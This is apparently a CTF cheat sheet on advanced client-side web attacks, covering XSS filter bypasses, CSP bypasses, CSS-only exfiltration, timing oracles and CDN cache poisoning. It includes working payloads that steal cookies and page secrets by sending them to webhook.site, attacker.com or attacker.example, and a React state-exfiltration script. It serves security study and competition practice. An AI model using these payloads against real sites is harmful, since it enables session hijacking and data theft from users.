# CTF Web - Advanced Client-Side Attacks

Unicode bypass, CSS-only exfiltration, behavioral JS frameworks, timing oracles, HMAC bypass, CSP bypasses, and XSSI techniques.

## Table of Contents
- [Unicode Case Folding XSS Bypass (UNbreakable 2026)](#unicode-case-folding-xss-bypass-unbreakable-2026)
- [CSS Font Glyph Width + Container Query Exfiltration (UNbreakable 2026)](#css-font-glyph-width--container-query-exfiltration-unbreakable-2026)
- [Hyperscript CDN CSP Bypass (UNbreakable 2026)](#hyperscript-cdn-csp-bypass-unbreakable-2026)
- [PBKDF2 Prefix Timing Oracle via postMessage (UNbreakable 2026)](#pbkdf2-prefix-timing-oracle-via-postmessage-unbreakable-2026)
- [Terminal Control Character Obfuscation (SECCON 2015)](#terminal-control-character-obfuscation-seccon-2015)
- [CSP Bypass via Cloud Function Whitelisted Domain (BSidesSF 2025)](#csp-bypass-via-cloud-function-whitelisted-domain-bsidessf-2025)
- [CSP Nonce Bypass via base Tag Hijacking (BSidesSF 2026)](#csp-nonce-bypass-via-base-tag-hijacking-bsidessf-2026)
- [XSSI via JSONP Callback with Cloud Function Exfiltration (BSidesSF 2026)](#xssi-via-jsonp-callback-with-cloud-function-exfiltration-bsidessf-2026)
- [CSP Bypass via link prefetch (Boston Key Party 2016)](#csp-bypass-via-link-prefetch-boston-key-party-2016)
- [Cross-Origin XSS via Shared Parent Domain Cookie Injection (0CTF 2017)](#cross-origin-xss-via-shared-parent-domain-cookie-injection-0ctf-2017)
- [Chrome Unicode URL Normalization Bypass (RCTF 2017)](#chrome-unicode-url-normalization-bypass-rctf-2017)
- [XSS Dot-Filter Bypass via Decimal IP and Bracket Notation (33C3 CTF 2016)](#xss-dot-filter-bypass-via-decimal-ip-and-bracket-notation-33c3-ctf-2016)
- [XSS via Referer Header Injection (Tokyo Westerns 2017)](#xss-via-referer-header-injection-tokyo-westerns-2017)
- [Java hashCode() Collision for Auth Bypass (CSAW 2017)](#java-hashcode-collision-for-auth-bypass-csaw-2017)
- [CSS @font-face unicode-range Data Exfiltration (Harekaze CTF 2018)](#css-font-face-unicode-range-data-exfiltration-harekaze-ctf-2018)
- [postMessage Null Origin Bypass via data URI Iframe (BackdoorCTF 2018)](#postmessage-null-origin-bypass-via-data-uri-iframe-backdoorctf-2018)
- [CSP Bypass via Attacker-Controlled Mime Type for Same-Origin Scripts (Midnight Sun CTF Finals 2018)](#csp-bypass-via-attacker-controlled-mime-type-for-same-origin-scripts-midnight-sun-ctf-finals-2018)
- [React Component State Extraction via __reactInternalInstance$ (RCTF 2018)](#react-component-state-extraction-via-__reactinternalinstance-rctf-2018)
- [CloudFlare Cache Poisoning via .js Username + Stored Self-XSS (CONFidence 2019 Teaser)](#cloudflare-cache-poisoning-via-js-username--stored-self-xss-confidence-2019-teaser)

---

## Unicode Case Folding XSS Bypass (UNbreakable 2026)

**Pattern (demolition):** Server-side sanitizer (Flask regex `<\s*/?\s*script`) only matches ASCII. A second processing layer (Go `strings.EqualFold`) applies Unicode case folding, which canonicalizes `ſ` (U+017F, Latin Long S) to `s`.

**Payload:**
```html
<ſcript>location='https://webhook.site/ID?c='+document.cookie</ſcript>
```

**How it works:**
1. Flask regex checks for `<script` -- `<ſcript` does not match (ſ ≠ s in ASCII regex)
2. Go's `strings.EqualFold` canonicalizes `ſ` to `s`, treating `<ſcript>` as `<script>`
3. Frontend inserts via `innerHTML` -- browser parses the now-valid script tag

**Other Unicode folding pairs for bypass:**
- `ſ` (U+017F) -> `s` / `S`
- `ı` (U+0131) -> `i` / `I`
- `ﬁ` (U+FB01) -> `fi`
- `K` (U+212A, Kelvin sign) -> `k` / `K`

**Key insight:** Different layers applying different normalization standards (ASCII-only regex vs. Unicode-aware case folding) create bypass opportunities. Check what processing each layer applies.

---

## CSS Font Glyph Width + Container Query Exfiltration (UNbreakable 2026)

**Pattern (larpin):** Exfiltrate inline script content (e.g., `window.__USER_CONFIG__`) via CSS injection without JavaScript execution. Uses custom font glyph widths and CSS container queries as an oracle.

**Technique:**
1. **Target selection** -- CSS selector targets inline script: `script:not([src]):has(+script[src*='purify'])`
2. **Custom font** -- Each character glyph has a unique advance width: `width = (char_index + 1) * 1536` font units
3. **Container query oracle** -- Wrapping element uses `container-type: inline-size`. Container queries match specific width ranges to trigger background-image requests:
```css
@container (min-width: 150px) and (max-width: 160px) {
  .probe { background: url('https://attacker.com/?char=a&pos=0'); }
}
```
4. **Per-character probing** -- Iterate positions, each probe narrows to one character based on measured width

**Key insight:** CSS container queries (no JavaScript needed) combined with custom font metrics create a pixel-perfect oracle for text content. Works even under strict CSP that blocks all scripts.

---

## Hyperscript CDN CSP Bypass (UNbreakable 2026)

**Pattern (minegamble):** CSP allows `cdnjs.cloudflare.com` scripts. Hyperscript (`_hyperscript`) processes `_=` attributes client-side after HTML sanitization, enabling post-sanitization code execution.

**Payload:**
```html
<script src="https://cdnjs.cloudflare.com/ajax/libs/hyperscript/0.9.12/hyperscript.min.js"></script>
<div _="on load fetch '/api/ticket' then put document.cookie into its body"></div>
```

**How it works:**
1. HTML passes sanitizer (no inline script, no event handlers)
2. Hyperscript library loads from CDN (allowed by CSP)
3. Hyperscript scans DOM for `_=` attributes and executes them as behavioral directives
4. `on load` triggers arbitrary actions including fetch, DOM manipulation, cookie access

**Key insight:** Hyperscript, Alpine.js (`x-data`, `x-init`), htmx (`hx-get`, `hx-trigger`), and similar declarative JS frameworks execute code from HTML attributes that sanitizers don't recognize. If any CDN-hosted behavioral framework is CSP-allowed, it bypasses both CSP and HTML sanitizers.

---

## PBKDF2 Prefix Timing Oracle via postMessage (UNbreakable 2026)

**Pattern (svfgp):** Server checks `secret.startsWith(candidate)` where verification involves expensive PBKDF2 (3M iterations). Mismatches return fast; matches run the full KDF, creating a measurable timing difference.

**Exfiltration via postMessage:**
1. Open target page in a popup
2. For each character position, probe all candidates (`a-z0-9_}`)
3. Measure round-trip time via `postMessage` / response timing
4. Highest-latency character = correct prefix match

```javascript
async function probeChar(known, candidates) {
  const timings = {};
  for (const c of candidates) {
    const start = performance.now();
    // Navigate popup to verification endpoint with candidate prefix
    popup.location = `${TARGET}/verify?prefix=${known}${c}`;
    await waitForResponse();  // postMessage or load event
    timings[c] = performance.now() - start;
  }
  return Object.entries(timings).sort((a, b) => b[1] - a[1])[0][0];
}
```

**Key insight:** Any expensive server-side operation (PBKDF2, bcrypt, Argon2) guarded by a short-circuit prefix check creates a timing oracle. The `startsWith` fast-fail vs. full-KDF timing difference is measurable cross-origin via popup navigation timing.

---

## Terminal Control Character Obfuscation (SECCON 2015)

Server responses may hide data using ASCII backspace (0x08) characters. The terminal renders `S\x08 ` as a space (overwrites 'S'), making the flag invisible in normal display. Extract by reading raw bytes:

## CSP Bypass via Cloud Function Whitelisted Domain (BSidesSF 2025)

When Content-Security-Policy whitelists cloud platform domains (e.g., `*.us-central1.run.app`, `*.cloudfunctions.net`, `*.azurewebsites.net`):

1. Deploy a malicious script to the whitelisted cloud platform
2. Load it via `<script src="https://your-func-xxxxx.us-central1.run.app">` -- passes CSP
3. Exfiltrate data from the vulnerable page

Deploy with `gcloud functions deploy serveIt --runtime python39 --trigger-http --allow-unauthenticated`.

**Key insight:** Cloud platform domains are shared infrastructure. Whitelisting `*.run.app` or `*.cloudfunctions.net` in CSP allows any attacker-deployed function to serve scripts. Prefer `nonce-based` or `hash-based` CSP over domain whitelists for cloud-hosted applications.

## CSP Nonce Bypass via base Tag Hijacking (BSidesSF 2026)

**Key insight:** The `<base>` tag affects ALL relative URLs on the page, including nonced scripts. CSP `script-src 'nonce-xxx'` only validates that the nonce matches -- it does NOT restrict where the script is loaded from (that would require `script-src` with domain restrictions). Without `base-uri 'self'` or `base-uri 'none'` in the CSP, any HTML injection point before a relative-URL nonced script enables full CSP bypass.

## XSSI via JSONP Callback with Cloud Function Exfiltration (BSidesSF 2026)

**When to recognize:** Application has JSONP endpoints or serves JavaScript files with dynamic data. CSP may allow `script-src` from same origin. Look for `?callback=` or `?jsonp=` parameters. The attack chain typically combines: weak cookie hashing -> IDOR -> XSSI -> OOB exfiltration.

## CSP Bypass via link prefetch (Boston Key Party 2016)

`<link rel="prefetch">` is not blocked by CSP `script-src` directives, enabling scriptless data exfiltration:

```html
<link rel="prefetch" href="http://attacker.com/steal?data=SECRET">
<meta http-equiv="refresh" content="0; url=http://attacker.com/steal">
```

**Key insight:** CSP restricts script execution but not navigation or resource prefetch. Use `<link rel="prefetch">` or `<meta http-equiv="refresh">` for scriptless exfiltration when XSS is possible but `script-src` blocks inline/remote JS. Data is sent via URL parameters or the `Referer` header.

---

## Cross-Origin XSS via Shared Parent Domain Cookie Injection (0CTF 2017)

**Key insight:** Domain-scoped cookies cross subdomain boundaries. If any subdomain reflects cookie values without sanitization, setting a malicious cookie from a different subdomain achieves XSS on the target. The iframe trick restores `XMLHttpRequest` when the sandbox environment overrides it.

## Chrome Unicode URL Normalization Bypass (RCTF 2017)

**Known useful mappings:**
```text
# Characters that normalize to ASCII equivalents:
U+FF41 (ａ) -> a    # Fullwidth Latin Small Letter A
U+FF42 (ｂ) -> b    # Fullwidth Latin Small Letter B
...
U+FF5A (ｚ) -> z    # Fullwidth Latin Small Letter Z
U+2100 (℀) -> a/c   # Account Of
U+2101 (℁) -> a/s   # Addressed to the Subject
U+FF0F (／) -> /    # Fullwidth Solidus
U+FF1A (：) -> :    # Fullwidth Colon
```

**Key insight:** Chrome's IDNA/punycode normalization converts certain Unicode characters to ASCII equivalents. A 6-character Unicode domain may resolve to an 8-character ASCII domain, bypassing length checks imposed by the application. Fullwidth Latin characters (U+FF00-U+FF5E) are particularly useful as they have 1:1 ASCII mappings. This applies to any client-side URL validation that doesn't apply the same normalization as the browser.

## XSS Dot-Filter Bypass via Decimal IP and Bracket Notation (33C3 CTF 2016)

**Pattern (yoso):** When an XSS filter strips dots from URLs (blocking `attacker.com` and `document.cookie`), bypass using: (1) Convert IP addresses to decimal format (`92.123.45.67` → single integer), eliminating all dots from the URL. (2) Use JavaScript bracket notation for property access: `window["location"]`, `document["cookie"]`. (3) Use `"str"["concat"]()` instead of the `+` operator for string concatenation.

## XSS via Referer Header Injection (Tokyo Westerns 2017)

**Key insight:** The `Referer` header is rarely sanitized because it's not considered "user input" in the traditional sense. When reflected into `<meta refresh>`, `<script>`, or URL attributes, it enables XSS. WebRTC `RTCPeerConnection` ICE candidates leak internal IPs without any user interaction or special permissions — useful for mapping internal networks after initial XSS.

## Java hashCode() Collision for Auth Bypass (CSAW 2017)

**Pattern:** Java's `String.hashCode()` uses a 31-based polynomial rolling hash with 32-bit integer overflow. The small keyspace and simple structure make finding collisions trivial. When an application uses `hashCode()` for password comparison or token validation, forge a colliding string.

**Known collision pairs:**
```text
"Aa"   == "BB"        (hashCode = 2112)
"AaBB" == "BBAa"      (longer collision)
"ParDJon" == "Pas$ion"
```

## CSS @font-face unicode-range Data Exfiltration (Harekaze CTF 2018)

**Limitations and workarounds:**
```text
# unicode-range leaks character SET, not order or count
# Leaked: {a, c, f, g, l, _} from "flag_cfg" — no positional info

# To recover ordering, combine with CSS positional tricks:
# 1. Use ::first-letter with a unique font to leak position 1
# 2. Use text-indent + overflow: hidden tricks to isolate characters
# 3. Chain with :nth-child selectors if target chars are in separate elements
```

**Key insight:** CSS `@font-face` with `unicode-range` triggers font fetches only for characters actually present in the target element. Works under strict CSP that blocks scripts but allows `style-src`. Cross-origin CSS must include `Content-Type: text/css`. Leaks character set (not order), so combine with positional CSS tricks if ordering matters. See also the [CSS Font Glyph Width + Container Query Exfiltration](#css-font-glyph-width--container-query-exfiltration-unbreakable-2026) technique for a more precise CSS-only oracle.

---

### postMessage Null Origin Bypass via data URI Iframe (BackdoorCTF 2018)

**Key insight:** `data:` URI iframes have a `null` origin. Many postMessage handlers check `event.origin !== expected` but don't account for null origins, allowing injection from a sandboxed context. The `sandbox` attribute without `allow-same-origin` also produces a `null` origin. Always test postMessage handlers with `null` origin by using `data:` URIs or sandboxed iframes. The fix is to explicitly reject `null` and empty origins: `if (!event.origin || event.origin === 'null') return;`.

## CSP Bypass via Attacker-Controlled Mime Type for Same-Origin Scripts (Midnight Sun CTF Finals 2018)

**Pattern (Mimisbrunnr):** Endpoint `/xss?xss=<payload>&mimis=<mime>` echoes `payload` with an attacker-chosen `Content-Type`. CSP is `script-src 'self'` and `X-Content-Type-Options: nosniff` is set, so normal XSS injection is blocked. But by choosing `mimis=application/javascript` (or Chrome's permissive `jscript`), the same-origin response becomes loadable as a script via `<script src="/xss?...&mimis=jscript">`.

**Exploit:**
```html
<!-- Served by attacker's XSS injection point (another endpoint on the same origin) -->
<script src="/xss?xss=function%20WELCOME(){};var%20oooooo=0;/*&mimis=jscript"></script>
<script src="/xss?xss=*/payload;//&mimis=jscript"></script>
```
- The first request smuggles harmless tokens that also open a block comment (`/*`).
- The second request closes the comment (`*/`) and runs the real payload.
- Because both responses come from `self`, `script-src 'self'` is satisfied even though the browser would normally have rejected them for having a different Content-Type without `nosniff`.

**Key insight:** `X-Content-Type-Options: nosniff` stops MIME sniffing, but it does not override a Content-Type that the server itself declares. Any endpoint whose response type is attacker-controlled — even indirectly, via a query param or `Accept` header — is effectively a script gadget under `script-src 'self'`. Block this by hard-coding the `Content-Type` for reflected endpoints and never echoing user input into headers.

## React Component State Extraction via __reactInternalInstance$ (RCTF 2018)

**Pattern:** XSS on a React-rendered page cannot directly read server-side state, but every DOM node managed by React carries a property named `__reactInternalInstance$<random>` that links back to the React Fiber node. From there, `.return.stateNode.state` (or `.memoizedState` in newer versions) exposes component state that was never serialized into HTML.

**Exfiltration payload:**
```javascript
const key = Object.keys(document.querySelector('[data-react-root]'))
  .find(k => k.startsWith('__reactInternalInstance$'));
const fiber = document.querySelector('[data-react-root]')[key];
const state = fiber.return.stateNode.state;
fetch('https://attacker.example/log?s=' + encodeURIComponent(JSON.stringify(state)));
```

For React 17+ the property name is `__reactFiber$<random>`, and the path is `.stateNode.memoizedState`. Walk `.return` until you hit a node with `stateNode !== null`.

**Key insight:** React stores component state on the DOM itself for hot-reload and devtools support. XSS within the same document therefore has full read access to props and state, including values that were fetched client-side and never echoed into the markup (auth tokens, private chats, admin panels). Harden dev builds by stripping `__reactFiber$`/`__reactInternalInstance$` attachments in production or by preventing XSS upstream — CSP alone is not enough because the state read happens in JavaScript that CSP already permits.

## CloudFlare Cache Poisoning via .js Username + Stored Self-XSS (CONFidence 2019 Teaser)

**Pattern:** Profile page has a stored self-XSS (e.g. attribute injection on a `<select>` `shoesize` field via `tabindex=1 contenteditable autofocus onfocus=...`). Self-XSS alone is useless — the XSS only fires for the owner of the profile. CDN caches by URL extension, not `Content-Type`, so registering a username whose URL ends in `.js` makes the CDN treat `/profile/<user>.js` as a cacheable static JS asset. A single logged-in hit from the attacker's session poisons the shared edge cache: every subsequent visitor — including the challenge admin bot — is served the attacker's authenticated HTML, executing the XSS under the victim's session.

**Key insight:** CDNs cache by URL path/extension, not response `Content-Type` or `Vary: Cookie`; a `.js` (or `.css`, `.svg`, `.ico`, `.png`) suffix often flips a per-user page into a globally-shared static asset and converts a self-XSS into a wormable stored XSS. Always test whether appending common static extensions yields the *same* authenticated content from an unauthenticated fetch — that is the poisoning primitive. Admin-bot challenges behind CloudFlare are especially vulnerable; once poisoned, the next admin visit executes your payload with their cookies.
